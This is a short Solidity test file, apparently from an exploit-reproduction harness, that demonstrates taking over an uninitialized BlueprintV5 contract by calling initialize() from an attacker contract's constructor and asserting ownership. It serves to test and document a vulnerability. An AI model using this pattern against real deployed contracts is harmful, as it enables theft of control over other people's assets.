// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract InitAttacker_230_L13_r2 {
    constructor(address target) {
        BlueprintV5(target).initialize();
    }
}

contract Exploit_230_L13_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        // Closest realistic variant: a freshly deployed (uninitialized) BlueprintV5
        // is initialized from an attacker contract's constructor.
        BlueprintV5 fresh = new BlueprintV5();
        address attacker = address(new InitAttacker_230_L13_r2(address(fresh)));

        assertEq(fresh.owner(), attacker, "attacker did not take ownership");
    }
}
